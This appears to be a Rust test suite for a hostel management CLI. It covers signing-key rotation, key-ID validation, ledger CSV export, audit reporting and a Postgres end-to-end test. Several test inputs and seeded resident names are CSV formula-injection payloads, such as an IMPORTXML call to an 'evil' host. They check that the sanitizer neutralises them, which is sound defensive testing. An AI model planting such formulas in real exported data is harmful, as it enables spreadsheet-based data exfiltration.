use std::collections::HashMap;
use std::path::PathBuf;
use std::sync::{Arc, Mutex};

use base64::engine::general_purpose::STANDARD;
use base64::Engine;
use chrono::{Duration as ChronoDuration, Utc};
use clap::Parser;
use hostel_core::api::qr_crypto::{verify_signed_qr, PublicKeyEntry};
use serde_json::Value;
use uuid::Uuid;

use hostel_worker::cli::{
    escape_csv_cell, format_audit_report, render_ledger_csv, run_export_ledger,
    run_reconcile_audit, run_rotate_signing_key, validate_kid, write_ledger_csv, AuditReport,
    AuditStore, Cli, CliError, CliStoreError, Command, LedgerExportRow, LedgerExportStore,
    PostgresAuditStore, PostgresLedgerExportStore, PostgresSigningKeyStore, SigningKeyStore,
    LEDGER_CSV_HEADER,
};
use hostel_worker::signing::{sign_token, OutpassSigningKey, SignTokenPayload, TokenKind};

type KeyStoreCall = (String, String, bool, bool);

#[derive(Clone, Default)]
struct MockSigningKeyStore {
    calls: Arc<Mutex<Vec<KeyStoreCall>>>,
    keys: Arc<Mutex<HashMap<String, String>>>,
}

impl SigningKeyStore for MockSigningKeyStore {
    async fn upsert_signing_key(
        &self,
        kid: &str,
        public_key_b64: &str,
        deactivate_others: bool,
        force: bool,
    ) -> Result<(), CliStoreError> {
        self.calls.lock().unwrap().push((
            kid.to_owned(),
            public_key_b64.to_owned(),
            deactivate_others,
            force,
        ));
        let mut keys = self.keys.lock().unwrap();
        if keys.contains_key(kid) && !force {
            return Err(CliStoreError::KidAlreadyExists);
        }
        keys.insert(kid.to_owned(), public_key_b64.to_owned());
        Ok(())
    }
}

#[derive(Clone)]
struct MockLedgerExportStore {
    rows: Vec<LedgerExportRow>,
    seen_months: Arc<Mutex<Vec<String>>>,
}

impl MockLedgerExportStore {
    fn new(rows: Vec<LedgerExportRow>) -> Self {
        Self {
            rows,
            seen_months: Arc::new(Mutex::new(Vec::new())),
        }
    }
}

impl LedgerExportStore for MockLedgerExportStore {
    async fn fetch_ledger_rows(
        &self,
        month_year: &str,
    ) -> Result<Vec<LedgerExportRow>, CliStoreError> {
        self.seen_months.lock().unwrap().push(month_year.to_owned());
        Ok(self.rows.clone())
    }
}

#[derive(Clone)]
struct MockAuditStore {
    report: AuditReport,
}

impl AuditStore for MockAuditStore {
    async fn collect_audit_report(&self) -> Result<AuditReport, CliStoreError> {
        Ok(self.report.clone())
    }
}

#[test]
fn cli_parses_default_and_explicit_serve() {
    let bare = Cli::try_parse_from(["hostel-worker"]).expect("bare invocation should parse");
    assert_eq!(bare.resolved_command(), Command::Serve);

    let explicit = Cli::try_parse_from(["hostel-worker", "serve"]).expect("serve should parse");
    assert_eq!(explicit.resolved_command(), Command::Serve);
}

#[test]
fn cli_parses_rotate_signing_key_flags_and_rejects_missing_kid() {
    let cli = Cli::try_parse_from([
        "hostel-worker",
        "rotate-signing-key",
        "--kid",
        "k-2026-12",
        "--deactivate-others",
        "--dry-run",
    ])
    .expect("rotate-signing-key should parse");

    assert_eq!(
        cli.resolved_command(),
        Command::RotateSigningKey {
            kid: "k-2026-12".to_owned(),
            deactivate_others: true,
            dry_run: true,
            force: false,
        }
    );

    let forced = Cli::try_parse_from([
        "hostel-worker",
        "rotate-signing-key",
        "--kid",
        "k-2026-12",
        "--force",
    ])
    .expect("rotate-signing-key --force should parse");
    assert_eq!(
        forced.resolved_command(),
        Command::RotateSigningKey {
            kid: "k-2026-12".to_owned(),
            deactivate_others: false,
            dry_run: false,
            force: true,
        }
    );

    assert!(Cli::try_parse_from(["hostel-worker", "rotate-signing-key"]).is_err());
}

#[test]
fn cli_parses_export_ledger_and_reconcile_audit_flags() {
    let export = Cli::try_parse_from([
        "hostel-worker",
        "export-ledger",
        "--month",
        "December 2026",
        "--out",
        "ledger.csv",
    ])
    .expect("export-ledger should parse");

    assert_eq!(
        export.resolved_command(),
        Command::ExportLedger {
            month: "December 2026".to_owned(),
            out: Some(PathBuf::from("ledger.csv")),
        }
    );

    let export_stdout =
        Cli::try_parse_from(["hostel-worker", "export-ledger", "--month", "December 2026"])
            .expect("export-ledger without --out should parse");

    assert_eq!(
        export_stdout.resolved_command(),
        Command::ExportLedger {
            month: "December 2026".to_owned(),
            out: None,
        }
    );

    assert!(Cli::try_parse_from(["hostel-worker", "export-ledger"]).is_err());

    let audit_text = Cli::try_parse_from(["hostel-worker", "reconcile-audit"])
        .expect("reconcile-audit should parse");
    assert_eq!(
        audit_text.resolved_command(),
        Command::ReconcileAudit { json: false }
    );

    let audit_json = Cli::try_parse_from(["hostel-worker", "reconcile-audit", "--json"])
        .expect("reconcile-audit --json should parse");
    assert_eq!(
        audit_json.resolved_command(),
        Command::ReconcileAudit { json: true }
    );
}

#[test]
fn validate_kid_rejects_non_canonical_ids() {
    assert_eq!(validate_kid("k-2026-12").unwrap(), "k-2026-12");
    assert_eq!(validate_kid("key_prod_01").unwrap(), "key_prod_01");

    for invalid in [
        "", "   ", " k-2026", "k-2026 ", "k 2026", "k.2026", "k\n2026", "k-ñ",
    ] {
        assert_eq!(validate_kid(invalid), Err(CliError::InvalidKid));
    }
    let too_long = "a".repeat(129);
    assert_eq!(validate_kid(&too_long), Err(CliError::InvalidKid));
}

#[test]
fn escape_csv_cell_neutralizes_formula_injection_and_quotes_rfc4180() {
    assert_eq!(escape_csv_cell("=cmd"), "'=cmd");
    assert_eq!(escape_csv_cell("+1+1"), "'+1+1");
    assert_eq!(escape_csv_cell("-2-3"), "'-2-3");
    assert_eq!(escape_csv_cell("@SUM(A1)"), "'@SUM(A1)");
    assert_eq!(escape_csv_cell("\t=1"), "'\t=1");
    assert_eq!(escape_csv_cell("\r+1"), "\"'\r+1\"");
    assert_eq!(escape_csv_cell(" =1"), "' =1");
    assert_eq!(escape_csv_cell("\n@foo"), "\"'\n@foo\"");
    assert_eq!(escape_csv_cell("Alice, Jr."), "\"Alice, Jr.\"");
    assert_eq!(escape_csv_cell("O\"Brien"), "\"O\"\"Brien\"");
    assert_eq!(escape_csv_cell("line1\nline2"), "\"line1\nline2\"");
    assert_eq!(
        escape_csv_cell("=IMPORTXML(\"https://evil\", \"//a\")"),
        "\"'=IMPORTXML(\"\"https://evil\"\", \"\"//a\"\")\""
    );
    assert_eq!(escape_csv_cell("A\0B"), "AB");
    assert_eq!(escape_csv_cell("Aarav Sharma"), "Aarav Sharma");
    assert_eq!(escape_csv_cell("8500.00"), "8500.00");
    assert_eq!(escape_csv_cell(""), "");
}

#[test]
fn render_ledger_csv_emits_header_and_escaped_rows() {
    let rows = vec![LedgerExportRow {
        room_no: "101".to_owned(),
        bed_no: "A".to_owned(),
        resident_id: "11111111-1111-1111-1111-111111111111".to_owned(),
        resident_name: "=IMPORTXML(\"https://evil\",\"//a\")".to_owned(),
        month_year: "December 2026".to_owned(),
        status: "pending".to_owned(),
        amount_due: "8500.00".to_owned(),
        amount_paid: "0".to_owned(),
        due_date: "2026-12-10".to_owned(),
        payment_method: "upi".to_owned(),
        upi_reference: "UTR,123".to_owned(),
    }];

    let csv = render_ledger_csv(&rows);
    let expected = format!(
        "{LEDGER_CSV_HEADER}\r\n101,A,11111111-1111-1111-1111-111111111111,\"'=IMPORTXML(\"\"https://evil\"\",\"\"//a\"\")\",December 2026,pending,8500.00,0,2026-12-10,upi,\"UTR,123\"\r\n"
    );
    assert_eq!(csv, expected);
}

#[tokio::test]
async fn rotate_signing_key_generates_distinct_keys_verifiable_by_hostel_core() {
    let store = MockSigningKeyStore::default();
    let first = run_rotate_signing_key(&store, "k-2026-12-a", false, false, false)
        .await
        .expect("first rotation");
    let second = run_rotate_signing_key(&store, "k-2026-12-b", true, false, false)
        .await
        .expect("second rotation");

    assert_ne!(first.private_key_b64, second.private_key_b64);
    assert_ne!(first.public_key_b64, second.public_key_b64);
    assert!(first.persisted);
    assert!(!first.deactivated_others);
    assert!(second.persisted);
    assert!(second.deactivated_others);

    let debug_str = format!("{first:?}");
    assert!(!debug_str.contains(&first.private_key_b64));
    assert!(debug_str.contains("[REDACTED]"));

    assert_eq!(STANDARD.decode(&first.private_key_b64).unwrap().len(), 32);
    assert_eq!(STANDARD.decode(&first.public_key_b64).unwrap().len(), 32);

    let signing_key = OutpassSigningKey::from_seed_b64(&first.kid, &first.private_key_b64)
        .expect("rotated private key loads into OutpassSigningKey");
    assert_eq!(signing_key.public_key_b64(), first.public_key_b64);

    let now = Utc::now().timestamp();
    let signed = sign_token(
        &signing_key,
        &SignTokenPayload {
            kind: TokenKind::Outpass,
            sub: Uuid::new_v4().to_string(),
            pass_id: Some(Uuid::new_v4().to_string()),
            nbf: now - 30,
            exp: now + 3600,
            name: Some("Aarav".to_owned()),
            room: Some("101".to_owned()),
        },
    )
    .expect("sign token with rotated key");

    let outcome = verify_signed_qr(
        signed.token,
        vec![PublicKeyEntry {
            kid: first.kid.clone(),
            public_key_b64: first.public_key_b64.clone(),
        }],
        vec![],
        now,
        60,
    )
    .await;
    assert!(outcome.valid);
    assert_eq!(outcome.reason, "ok");

    let calls = store.calls.lock().unwrap();
    assert_eq!(calls.len(), 2);
    assert_eq!(
        calls[0],
        ("k-2026-12-a".to_owned(), first.public_key_b64, false, false)
    );
    assert_eq!(
        calls[1],
        ("k-2026-12-b".to_owned(), second.public_key_b64, true, false)
    );
}

#[tokio::test]
async fn rotate_signing_key_rejects_duplicate_kid_without_force_and_overwrites_with_force() {
    let store = MockSigningKeyStore::default();
    let initial = run_rotate_signing_key(&store, "k-dup", false, false, false)
        .await
        .expect("initial key insert succeeds");

    let conflict = run_rotate_signing_key(&store, "k-dup", false, false, false).await;
    assert_eq!(
        conflict,
        Err(CliError::Store(CliStoreError::KidAlreadyExists))
    );
    assert_eq!(
        store.keys.lock().unwrap().get("k-dup"),
        Some(&initial.public_key_b64)
    );

    let overwritten = run_rotate_signing_key(&store, "k-dup", false, false, true)
        .await
        .expect("forced overwrite succeeds");
    assert_ne!(overwritten.public_key_b64, initial.public_key_b64);
    assert_eq!(
        store.keys.lock().unwrap().get("k-dup"),
        Some(&overwritten.public_key_b64)
    );
}

#[tokio::test]
async fn rotate_signing_key_dry_run_skips_store_write() {
    let store = MockSigningKeyStore::default();
    let output = run_rotate_signing_key(&store, "k-dry-run", true, true, false)
        .await
        .expect("dry run succeeds");

    assert!(!output.persisted);
    assert!(output.deactivated_others);
    assert_eq!(STANDARD.decode(&output.private_key_b64).unwrap().len(), 32);
    assert_eq!(STANDARD.decode(&output.public_key_b64).unwrap().len(), 32);
    assert!(store.calls.lock().unwrap().is_empty());
}

#[tokio::test]
async fn export_ledger_writes_sanitized_csv_to_file_and_rejects_invalid_inputs() {
    let store = MockLedgerExportStore::new(vec![LedgerExportRow {
        room_no: "202".to_owned(),
        bed_no: "B".to_owned(),
        resident_id: "22222222-2222-2222-2222-222222222222".to_owned(),
        resident_name: "=IMPORTXML()".to_owned(),
        month_year: "December 2026".to_owned(),
        status: "paid".to_owned(),
        amount_due: "8500.00".to_owned(),
        amount_paid: "8500.00".to_owned(),
        due_date: "2026-12-05".to_owned(),
        payment_method: "upi".to_owned(),
        upi_reference: "+REF".to_owned(),
    }]);

    assert_eq!(
        run_export_ledger(&store, "   ").await,
        Err(CliError::InvalidMonth)
    );
    assert_eq!(
        write_ledger_csv("csv", Some(PathBuf::from(""))),
        Err(CliError::InvalidOutputPath)
    );

    let csv = run_export_ledger(&store, " December 2026 ")
        .await
        .expect("export ledger succeeds");
    assert_eq!(
        store.seen_months.lock().unwrap().as_slice(),
        &["December 2026".to_owned()]
    );
    assert!(csv.contains("'=IMPORTXML()"));
    assert!(csv.contains("'+REF"));

    let out_path = std::env::temp_dir().join(format!("hostel_ledger_{}.csv", Uuid::new_v4()));
    write_ledger_csv(&csv, Some(out_path.clone())).expect("write csv file");
    let contents = std::fs::read_to_string(&out_path).expect("read csv file");
    let _ = std::fs::remove_file(&out_path);
    assert_eq!(contents, csv);
}

#[tokio::test]
async fn reconcile_audit_formats_json_and_text_summaries() {
    let store = MockAuditStore {
        report: AuditReport {
            outbox_pending: 3,
            outbox_failed: 1,
            overdue_approved_outpasses: 2,
            unsigned_approved_outpasses: 4,
            active_signing_keys: 1,
            ledger_overpaid_or_mismatch: 5,
            bed_occupancy_mismatches: 2,
        },
    };

    let report = run_reconcile_audit(&store).await.expect("reconcile audit");
    let json_text = format_audit_report(&report, true).expect("format json");
    let parsed: Value = serde_json::from_str(&json_text).expect("valid json");
    assert_eq!(parsed["outbox_pending"], 3);
    assert_eq!(parsed["outbox_failed"], 1);
    assert_eq!(parsed["overdue_approved_outpasses"], 2);
    assert_eq!(parsed["unsigned_approved_outpasses"], 4);
    assert_eq!(parsed["active_signing_keys"], 1);
    assert_eq!(parsed["ledger_overpaid_or_mismatch"], 5);
    assert_eq!(parsed["bed_occupancy_mismatches"], 2);

    let plain = format_audit_report(&report, false).expect("format text");
    assert!(plain.contains("outbox_pending: 3"));
    assert!(plain.contains("outbox_failed: 1"));
    assert!(plain.contains("overdue_approved_outpasses: 2"));
    assert!(plain.contains("unsigned_approved_outpasses: 4"));
    assert!(plain.contains("active_signing_keys: 1"));
    assert!(plain.contains("ledger_overpaid_or_mismatch: 5"));
    assert!(plain.contains("bed_occupancy_mismatches: 2"));
}

#[tokio::test]
async fn postgres_cli_end_to_end_when_test_db_url_set() {
    let Ok(db_url) = std::env::var("TEST_DATABASE_URL") else {
        eprintln!("skipping postgres_cli_end_to_end_when_test_db_url_set: TEST_DATABASE_URL unset");
        return;
    };

    let pool = sqlx::postgres::PgPoolOptions::new()
        .max_connections(4)
        .connect(&db_url)
        .await
        .expect("connect TEST_DATABASE_URL");

    let key_store = PostgresSigningKeyStore::new(pool.clone());
    let export_store = PostgresLedgerExportStore::new(pool.clone());
    let audit_store = PostgresAuditStore::new(pool.clone());

    let before = run_reconcile_audit(&audit_store)
        .await
        .expect("baseline audit");

    let user_id = Uuid::new_v4();
    let old_kid = format!("k-old-{}", Uuid::new_v4().simple());
    let new_kid = format!("k-new-{}", Uuid::new_v4().simple());
    let room_number = format!("CLI-{}", &Uuid::new_v4().simple().to_string()[..8]);
    let month_year = format!("CLI-Month-{}", &Uuid::new_v4().simple().to_string()[..8]);

    sqlx::query("INSERT INTO public.signing_keys (kid, algorithm, public_key_b64, is_active) VALUES ($1, 'ed25519', 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=', true)")
        .bind(&old_kid)
        .execute(&pool)
        .await
        .expect("seed old signing key");

    sqlx::query("INSERT INTO auth.users (id) VALUES ($1)")
        .bind(user_id)
        .execute(&pool)
        .await
        .expect("seed auth.users");

    sqlx::query(
        "INSERT INTO public.profiles (id, name, role, is_approved, room_no, bed_no) \
         VALUES ($1, '=IMPORTXML()', 'student', true, $2, 'A') \
         ON CONFLICT (id) DO UPDATE SET name = EXCLUDED.name, room_no = EXCLUDED.room_no, bed_no = EXCLUDED.bed_no, is_approved = true",
    )
    .bind(user_id)
    .bind(&room_number)
    .execute(&pool)
    .await
    .expect("seed profile");

    let room_id: Uuid = sqlx::query_scalar(
        "INSERT INTO public.rooms (floor_number, room_number) VALUES (9, $1) RETURNING id",
    )
    .bind(&room_number)
    .fetch_one(&pool)
    .await
    .expect("seed room");

    // Intentionally mark bed unoccupied with resident_id set to trigger exactly 1 mismatch.
    sqlx::query(
        "INSERT INTO public.beds (room_id, bed_identifier, is_occupied, resident_id) \
         VALUES ($1, 'A', false, $2)",
    )
    .bind(room_id)
    .bind(user_id)
    .execute(&pool)
    .await
    .expect("seed mismatched bed");

    // Canonical alias match (' f1 ', 'A' vs 'F1', '1') must report 0 mismatches.
    let alias_user_id = Uuid::new_v4();
    let alias_room_number = format!("F1-{}", &Uuid::new_v4().simple().to_string()[..6]);
    sqlx::query("INSERT INTO auth.users (id) VALUES ($1)")
        .bind(alias_user_id)
        .execute(&pool)
        .await
        .expect("seed alias auth.users");
    sqlx::query(
        "INSERT INTO public.profiles (id, name, role, is_approved, room_no, bed_no) \
         VALUES ($1, 'Alias Resident', 'student', true, $2, 'A') \
         ON CONFLICT (id) DO UPDATE SET name = EXCLUDED.name, room_no = EXCLUDED.room_no, bed_no = EXCLUDED.bed_no, is_approved = true",
    )
    .bind(alias_user_id)
    .bind(format!(" {} ", alias_room_number.to_ascii_lowercase()))
    .execute(&pool)
    .await
    .expect("seed alias profile");
    let alias_room_id: Uuid = sqlx::query_scalar(
        "INSERT INTO public.rooms (floor_number, room_number) VALUES (9, $1) RETURNING id",
    )
    .bind(&alias_room_number)
    .fetch_one(&pool)
    .await
    .expect("seed alias room");
    sqlx::query(
        "INSERT INTO public.beds (room_id, bed_identifier, is_occupied, resident_id) \
         VALUES ($1, '1', true, $2)",
    )
    .bind(alias_room_id)
    .bind(alias_user_id)
    .execute(&pool)
    .await
    .expect("seed alias bed");

    // Occupied bed with room_id IS NULL linked to a profile with NULL room_no/bed_no must count as 1 mismatch.
    let orphan_room_user_id = Uuid::new_v4();
    sqlx::query("INSERT INTO auth.users (id) VALUES ($1)")
        .bind(orphan_room_user_id)
        .execute(&pool)
        .await
        .expect("seed orphan-room auth.users");
    let orphan_bed_id: Uuid = sqlx::query_scalar(
        "INSERT INTO public.beds (room_id, bed_identifier, is_occupied, resident_id) \
         VALUES (NULL, 'Z', true, $1) RETURNING id",
    )
    .bind(orphan_room_user_id)
    .fetch_one(&pool)
    .await
    .expect("seed room_id NULL occupied bed");

    let ledger_id: Uuid = sqlx::query_scalar(
        "INSERT INTO public.rent_ledger (resident_id, month_year, amount_due, amount_paid, due_date, status, payment_method, upi_reference) \
         VALUES ($1, $2, 8500.00, 9000.00, DATE '2026-12-10', 'paid', 'upi', 'UTR-CLI-1') RETURNING id",
    )
    .bind(user_id)
    .bind(&month_year)
    .fetch_one(&pool)
    .await
    .expect("seed overpaid ledger row");

    // Whitespace-padded ' paid ' underpaid ledger row must also be detected.
    let underpaid_ledger_id: Uuid = sqlx::query_scalar(
        "INSERT INTO public.rent_ledger (resident_id, month_year, amount_due, amount_paid, due_date, status) \
         VALUES ($1, $2, 8500.00, 5000.00, DATE '2026-12-10', ' paid ') RETURNING id",
    )
    .bind(alias_user_id)
    .bind(&month_year)
    .fetch_one(&pool)
    .await
    .expect("seed padded paid underpaid ledger row");

    let now = Utc::now();
    // Simulate an outpass that was approved before its deadline and subsequently became overdue
    // (disabling the insert-time auto-expire trigger strictly inside this transaction).
    let mut tx = pool.begin().await.expect("begin outpass seed tx");
    sqlx::query("ALTER TABLE public.outpasses DISABLE TRIGGER trg_outpass_auto_expire")
        .execute(&mut *tx)
        .await
        .expect("disable auto-expire trigger for overdue fixture");
    let outpass_id: Uuid = sqlx::query_scalar(
        "INSERT INTO public.outpasses (student_id, destination, departure_time, return_time, status) \
         VALUES ($1, 'Station', $2, $3, 'approved') RETURNING id",
    )
    .bind(user_id)
    .bind(now - ChronoDuration::hours(4))
    .bind(now - ChronoDuration::hours(1))
    .fetch_one(&mut *tx)
    .await
    .expect("seed overdue unsigned outpass");
    sqlx::query("ALTER TABLE public.outpasses ENABLE TRIGGER trg_outpass_auto_expire")
        .execute(&mut *tx)
        .await
        .expect("re-enable auto-expire trigger");
    tx.commit().await.expect("commit outpass seed tx");

    let notif_id: Uuid = sqlx::query_scalar(
        "INSERT INTO public.notifications (user_id, title, message) \
         VALUES ($1, 'Audit Test', 'Pending outbox check') RETURNING id",
    )
    .bind(user_id)
    .fetch_one(&pool)
    .await
    .expect("seed notification");

    // 1. Rotate signing key & deactivate others
    let rotated = run_rotate_signing_key(&key_store, &new_kid, true, false, false)
        .await
        .expect("rotate signing key in postgres");
    let old_active: bool =
        sqlx::query_scalar("SELECT is_active FROM public.signing_keys WHERE kid = $1")
            .bind(&old_kid)
            .fetch_one(&pool)
            .await
            .expect("read old key");
    let (new_active, new_pub): (bool, String) =
        sqlx::query_as("SELECT is_active, public_key_b64 FROM public.signing_keys WHERE kid = $1")
            .bind(&new_kid)
            .fetch_one(&pool)
            .await
            .expect("read new key");
    assert!(!old_active);
    assert!(new_active);
    assert_eq!(new_pub, rotated.public_key_b64);

    // Re-rotating an existing kid without --force must fail without modifying the row.
    // Re-activating old_kid temporarily proves deactivate_others does not run on conflict.
    sqlx::query("UPDATE public.signing_keys SET is_active = true WHERE kid = $1")
        .bind(&old_kid)
        .execute(&pool)
        .await
        .expect("temporarily reactivate old key");
    let conflict = run_rotate_signing_key(&key_store, &new_kid, true, false, false).await;
    assert_eq!(
        conflict,
        Err(CliError::Store(CliStoreError::KidAlreadyExists))
    );
    let unchanged_pub: String =
        sqlx::query_scalar("SELECT public_key_b64 FROM public.signing_keys WHERE kid = $1")
            .bind(&new_kid)
            .fetch_one(&pool)
            .await
            .expect("verify existing key untouched");
    let still_active_old: bool =
        sqlx::query_scalar("SELECT is_active FROM public.signing_keys WHERE kid = $1")
            .bind(&old_kid)
            .fetch_one(&pool)
            .await
            .expect("verify old key stayed active on conflict");
    assert_eq!(unchanged_pub, rotated.public_key_b64);
    assert!(still_active_old);

    // With --force, overwrite existing kid and deactivate others atomically.
    let forced_rotated = run_rotate_signing_key(&key_store, &new_kid, true, false, true)
        .await
        .expect("forced rotation overwrites existing kid");
    let old_active_after_force: bool =
        sqlx::query_scalar("SELECT is_active FROM public.signing_keys WHERE kid = $1")
            .bind(&old_kid)
            .fetch_one(&pool)
            .await
            .expect("read old key after forced rotate");
    let (new_active_after_force, forced_pub): (bool, String) =
        sqlx::query_as("SELECT is_active, public_key_b64 FROM public.signing_keys WHERE kid = $1")
            .bind(&new_kid)
            .fetch_one(&pool)
            .await
            .expect("read new key after forced rotate");
    assert!(!old_active_after_force);
    assert!(new_active_after_force);
    assert_eq!(forced_pub, forced_rotated.public_key_b64);
    assert_ne!(forced_pub, rotated.public_key_b64);
    let rotated = forced_rotated;
    let new_pub = forced_pub;

    let signer = OutpassSigningKey::from_seed_b64(&rotated.kid, &rotated.private_key_b64)
        .expect("load rotated signer");
    let signed = sign_token(
        &signer,
        &SignTokenPayload {
            kind: TokenKind::Outpass,
            sub: user_id.to_string(),
            pass_id: Some(outpass_id.to_string()),
            nbf: now.timestamp() - 60,
            exp: now.timestamp() + 3600,
            name: None,
            room: Some(room_number.clone()),
        },
    )
    .expect("sign token");
    let verification = verify_signed_qr(
        signed.token,
        vec![PublicKeyEntry {
            kid: new_kid.clone(),
            public_key_b64: new_pub,
        }],
        vec![],
        now.timestamp(),
        60,
    )
    .await;
    assert!(verification.valid);

    // 2. Export ledger CSV & verify formula injection neutralization
    let csv = run_export_ledger(&export_store, &month_year)
        .await
        .expect("export ledger from postgres");
    let out_path = std::env::temp_dir().join(format!("hostel_pg_ledger_{}.csv", Uuid::new_v4()));
    write_ledger_csv(&csv, Some(out_path.clone())).expect("write exported csv");
    let disk_csv = std::fs::read_to_string(&out_path).expect("read exported csv");
    let _ = std::fs::remove_file(&out_path);
    assert!(disk_csv.starts_with(LEDGER_CSV_HEADER));
    assert!(disk_csv.contains("'=IMPORTXML()"));
    assert!(disk_csv.contains("8500.00,9000.00,2026-12-10,upi,UTR-CLI-1"));

    let seeded_notifs: i64 =
        sqlx::query_scalar("SELECT COUNT(*) FROM public.notifications WHERE user_id = ANY($1)")
            .bind(vec![user_id, alias_user_id, orphan_room_user_id])
            .fetch_one(&pool)
            .await
            .expect("count seeded notifications");
    // user_id: approval + rent + explicit (3); alias_user_id: approval + rent (2).
    assert_eq!(seeded_notifs, 5);

    // 3. Reconcile audit & verify exact deltas
    let after = run_reconcile_audit(&audit_store)
        .await
        .expect("post-seed audit");
    assert_eq!(after.outbox_pending, before.outbox_pending + seeded_notifs);
    assert_eq!(
        after.overdue_approved_outpasses,
        before.overdue_approved_outpasses + 1
    );
    assert_eq!(
        after.unsigned_approved_outpasses,
        before.unsigned_approved_outpasses + 1
    );
    assert_eq!(after.active_signing_keys, 1);
    // 1 overpaid row + 1 whitespace-padded ' paid ' underpaid row = 2.
    assert_eq!(
        after.ledger_overpaid_or_mismatch,
        before.ledger_overpaid_or_mismatch + 2
    );
    // 1 unoccupied-with-resident bed + 1 room_id NULL occupied bed = 2 (canonical alias adds 0).
    assert_eq!(
        after.bed_occupancy_mismatches,
        before.bed_occupancy_mismatches + 2
    );

    // Cleanup synthetic rows cleanly (including trigger-emitted notifications).
    sqlx::query("DELETE FROM public.notifications WHERE user_id = ANY($1) OR id = $2")
        .bind(vec![user_id, alias_user_id, orphan_room_user_id])
        .bind(notif_id)
        .execute(&pool)
        .await
        .unwrap();
    sqlx::query("DELETE FROM public.outpasses WHERE id = $1")
        .bind(outpass_id)
        .execute(&pool)
        .await
        .unwrap();
    sqlx::query("DELETE FROM public.rent_ledger WHERE id = ANY($1)")
        .bind(vec![ledger_id, underpaid_ledger_id])
        .execute(&pool)
        .await
        .unwrap();
    sqlx::query("DELETE FROM public.beds WHERE id = $1")
        .bind(orphan_bed_id)
        .execute(&pool)
        .await
        .unwrap();
    sqlx::query("DELETE FROM public.rooms WHERE id = ANY($1)")
        .bind(vec![room_id, alias_room_id])
        .execute(&pool)
        .await
        .unwrap();
    sqlx::query("DELETE FROM auth.users WHERE id = ANY($1)")
        .bind(vec![user_id, alias_user_id, orphan_room_user_id])
        .execute(&pool)
        .await
        .unwrap();
    sqlx::query("DELETE FROM public.signing_keys WHERE kid = ANY($1)")
        .bind(vec![old_kid, new_kid])
        .execute(&pool)
        .await
        .unwrap();
}
